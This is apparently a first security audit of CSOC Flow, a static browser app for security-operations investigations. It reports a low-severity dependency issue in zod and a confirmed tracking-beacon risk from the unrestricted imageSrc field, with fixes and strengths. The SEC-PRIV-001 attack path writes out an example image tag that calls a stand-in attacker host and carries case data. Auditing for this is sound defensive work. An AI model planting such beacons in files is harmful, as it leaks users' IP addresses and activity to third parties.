# Security audit — CSOC Flow

Date: 2026-11-22 · Branch: `main` · Commit: `b1b1651721d95af97215ad161ed3649a410fa719`  
Method: `ai_sec.md` (8-phase evidence-based AppSec audit). Canonical source: `findings.json`.

## Executive summary

One low-severity confirmed finding and one low item to validate. Imported investigation files can set a node's imageSrc to any string, and the canvas renders it as <img src>: opening a shared file makes the analyst's browser fetch an attacker-chosen URL, revealing their IP address and the moment the file was opened. There is no CSP to stop it. This is a privacy and OPSEC issue for a SOC tool, not code execution. The second item: zod 4.4.x, which validates imported files, is below the fix for a memory-exhaustion advisory; a crafted file could crash the importing tab. Everything else checked out: the HTML report escapes every text field, imported use-case links are limited to http(s), and Navigator layers only add technique ids that exist in the local knowledge base.

| Severity      | Count |
| ------------- | ----- |
| CRITICAL      | 0     |
| HIGH          | 0     |
| MEDIUM        | 0     |
| LOW           | 2     |
| INFORMATIONAL | 0     |

Confirmed: 1 · Validation required: 1

## Architecture

```
ANALYST (browser) -> GitHub Pages (static SPA)
SPA -> public/data knowledge base (fetch, same origin) -> canvas / details / reports
Imported files (investigation, Navigator layer, use case) -> JSON.parse -> zod schemas -> stores (zustand) -> IndexedDB (dexie)
Exports: PNG/JPG (html-to-image), PDF (jspdf), PPTX (pptxgenjs), JSON
```

- React 19, @xyflow/react canvas, zustand stores, dexie (IndexedDB), zod 4 import schemas
- No backend, no accounts; all data stays in the browser
- Executive report built as an HTML string with escapeHtml() and rendered off-screen for capture

Trust boundaries:

- Files received from other analysts or the internet -> import parsers (untrusted)
- Imported fields -> DOM attributes (href, img src) and the HTML report
- Browser -> remote hosts referenced by imported data

## Attack surface

No server. The realistic attacker is whoever supplies a file the analyst imports (a shared investigation, a Navigator layer from a feed, a community use case).

- Import button: investigation JSON (investigationZodSchema) or Navigator layer (attackNavigatorImport.ts)
- Use-case import (parseUseCase.ts): links restricted to http(s) since 2026-10-21
- Canvas paste: images read locally as data: URLs
- Rendering sinks: UseCaseCard/DetailsPanel <a href>, ImageNode <img src>, exportModels.captureHtml innerHTML (report HTML)

## Findings

| ID           | Severity | Status              | Title                                                                             |
| ------------ | -------- | ------------------- | --------------------------------------------------------------------------------- |
| SEC-DEPS-001 | LOW      | VALIDATION REQUIRED | zod 4.4.x validates imported files and is below the memory-exhaustion fix         |
| SEC-PRIV-001 | LOW      | CONFIRMED           | Imported investigation can make the browser load a remote image (tracking beacon) |

## SEC-DEPS-001 — zod 4.4.x validates imported files and is below the memory-exhaustion fix

Status: VALIDATION REQUIRED  
Severity: LOW  
Confidence: MEDIUM  
Category: Dependencies and supply chain

Affected component: Import parsers (investigation, use case)  
File: package.json; package-lock.json; src/features/use-cases/import/parseUseCase.ts  
Lines: package.json:34 "zod": "^4.4.3"; parseUseCase.ts:49-50 (constrained arrays .min(1))  
Function/Route: parseUseCase(), investigationSchema.safeParse()

Evidence:

```
npm audit --omit=dev (main lockfile): zod high <4.6.6 'Zod can exhaust memory while validating oversized constrained collections'
parseUseCase.ts:49  tactics: z.array(z.string().regex(...)).min(1),
```

**Attack path:**

SOURCE: crafted use-case or investigation file
→ TRANSFORMATION: JSON.parse
→ MISSING CONTROL: vulnerable zod version on a constrained collection schema
→ SINK: schema validation in the browser tab
→ IMPACT: tab memory exhaustion (crash) during import

**Preconditions:**

Analyst imports the crafted file. The exact payload was not reproduced.

**Exploitability:**

Client-side denial of service of the importing tab only; data in IndexedDB is unaffected.

**Impact:**

Annoyance-level availability issue for the person who opened the file.

**Recommended remediation:**

Bump zod to ^4.6.6 (minor version, same API). Optionally reject import files above a size limit before JSON.parse.

**Verification criteria:**

npm audit --omit=dev no longer lists zod; import tests pass.

---

## SEC-PRIV-001 — Imported investigation can make the browser load a remote image (tracking beacon)

Status: CONFIRMED  
Severity: LOW  
Confidence: HIGH  
Category: Input validation / privacy (outbound request from untrusted data)

Affected component: Investigation import -> canvas image node  
File: src/features/investigation/repository/investigationZodSchema.ts; src/features/canvas/components/Canvas.tsx; src/features/canvas/nodeTypes/ImageNode.tsx; index.html  
Lines: investigationZodSchema.ts:41; Canvas.tsx:408; ImageNode.tsx:37; index.html (no CSP meta)  
Function/Route: investigationSchema node.imageSrc -> toFlowNodes data.src -> ImageNode

Evidence:

```
investigationZodSchema.ts:41  imageSrc: z.string().optional(),
Canvas.tsx:408               src: n.imageSrc ?? '',
ImageNode.tsx:37             <img src={src} alt={t('nodeVisual.image')} draggable={false} />
index.html: no Content-Security-Policy; GitHub Pages sends none
```

**Attack path:**

SOURCE: investigation JSON shared with the analyst (email, ticket, chat)
→ TRANSFORMATION: JSON.parse -> investigationSchema accepts any string for imageSrc
→ MISSING CONTROL: no scheme/origin restriction (pasted images are always data: URLs, so remote URLs are never needed) and no CSP img-src
→ SINK: <img src="https://attacker.example/p.gif?case=..."> rendered when the canvas loads
→ IMPACT: attacker learns the analyst's IP, user agent and when the file was opened

**Preconditions:**

The analyst imports a file prepared by the attacker. No further interaction.

**Exploitability:**

Trivial to craft. Impact is limited to information disclosure through the request; img src does not execute script (javascript: and SVG scripts are inert in <img>).

**Impact:**

OPSEC leak for a security-operations tool: an adversary can confirm that defenders opened a planted case file and learn their egress IP.

**Recommended remediation:**

Accept only data:image/(png|jpeg|gif|webp);base64 URLs for imageSrc in the zod schema (matching what paste produces), dropping or blanking anything else on import. Add a CSP meta tag (img-src 'self' data: blob:; default-src 'self') as a second layer.

**Verification criteria:**

Unit test: importing a node with imageSrc 'https://example.com/x.png' is rejected or stripped; a data:image/png;base64 value still loads. Browser check: opening such a file produces no network request to the remote host.

---

## Security strengths

- **Report HTML escapes every text field** — src/features/report/generators/executiveReport.ts:48 escapeHtml() (& < > ") applied to all string interpolations; numeric fields (score, ordinal) are computed by the app (reportFacts.ts:31,38).
- **Imported links limited to http(s)** — src/features/use-cases/import/parseUseCase.ts:27-30 webUrl = z.string().url().refine(/^https?:\/\//i) (commit of 2026-10-21, merged).
- **Navigator layers cannot inject content** — attackNavigatorImport.ts: entries mapped to techniques that exist in the local knowledge base; unknown ids reported, not rendered.
- **Schema validation on every import** — InvestigationRepository.import() uses investigationSchema; failures raise InvalidInvestigationFileError and nothing is loaded.
- **Pasted images stay local** — Canvas.tsx: FileReader.readAsDataURL; no upload.
- **Supply-chain care** — dompurify pinned through overrides; image-size advisory assessed (pptxgenjs only receives the app's own PNG captures).

## Coverage report

| Area                   | Result                         | Detail                                                                                                                                                                         |
| ---------------------- | ------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Discovery              | Reviewed                       | 236 tracked files; stack, deploy (GitHub Pages via Actions), import/export paths.                                                                                              |
| A. Authentication      | NOT APPLICABLE                 | No accounts or server.                                                                                                                                                         |
| B. Authorization       | NOT APPLICABLE                 | Single-user browser app.                                                                                                                                                       |
| C. Secrets             | Reviewed                       | Source, workflows (only GITHUB_TOKEN-scoped Pages permissions), data files and history: none. The 2026-10-21 commit removed a LAN address and a laptop path from public files. |
| D. Injection           | Reviewed                       | 3 import parsers, all zod-validated; fetch() only to same-origin knowledge files and demo cases.                                                                               |
| E. XSS                 | Reviewed                       | 5 sinks: 3 <a href> (2 restricted to http(s) at import, 1 from shipped knowledge data), 1 innerHTML (escaped report HTML), 1 <img src> (SEC-PRIV-001, no script execution).    |
| F. Browser security    | Reviewed (live)                | GitHub Pages: HTTPS; no CSP (cannot set headers; a meta CSP is possible). Contributes to SEC-PRIV-001.                                                                         |
| G. Logging             | NOT APPLICABLE                 | No server; no telemetry.                                                                                                                                                       |
| H. Dependencies        | Reviewed                       | zod (SEC-DEPS-001); image-size via pptxgenjs (high, own PNGs only: not reachable); dompurify via jspdf (low, jsPDF.html() not used).                                           |
| I. Deployment / config | Reviewed                       | deploy.yml uses pages: write, id-token: write scoped to the deploy job; actions pinned by major tag.                                                                           |
| J. Backup / recovery   | NOT VERIFIABLE FROM REPOSITORY | Investigations live in the browser's IndexedDB; JSON export is the user's backup.                                                                                              |
| Phase 4 AI security    | NOT APPLICABLE                 | No AI components in the app.                                                                                                                                                   |

## Prioritized remediation

1. **P2** — Restrict imageSrc to data:image URLs on import and add a meta CSP (default-src 'self'; img-src 'self' data: blob:). (SEC-PRIV-001)
2. **P3** — Bump zod to ^4.6.6 and add an import size limit. (SEC-DEPS-001)

## Scope and limitations

First audit. Whole repository at the commit above (Forgejo main = GitHub main): React SPA sources, import/export code, knowledge-base loader, report generator, public/data knowledge files and JSON schemas, build scripts, GitHub Actions CI and Pages deploy. Live check of the GitHub Pages deployment. The local checkout (15 commits behind) was not used for code review.

- Static review; the import flows were not exercised in a browser in this round.
- Repository functions outside the import/render paths (canvas layout, timeline, correlation scoring) were sampled, not read line by line.
